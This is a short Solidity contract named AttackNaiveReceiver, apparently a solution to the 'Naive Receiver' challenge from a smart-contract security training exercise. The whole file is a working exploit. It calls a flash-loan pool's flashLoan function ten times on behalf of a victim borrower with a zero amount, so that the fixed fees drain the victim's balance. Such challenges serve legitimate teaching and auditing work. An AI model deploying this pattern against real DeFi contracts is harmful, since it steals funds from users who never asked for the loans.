pragma solidity ^0.8.25;
import "../naive-receiver/NaiveReceiverPool.sol";
import {IERC3156FlashBorrower} from
    "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";

contract AttackNaiveReceiver {
    NaiveReceiverPool public pool;

    constructor(address payable _pool) {
        pool = NaiveReceiverPool(_pool);
    }

    function attack(address victim) external {
        address token = address(pool.weth());

        for (uint256 i = 0; i < 10; i++) {
            pool.flashLoan(IERC3156FlashBorrower(victim),  token,  0,"");
        }
    }
}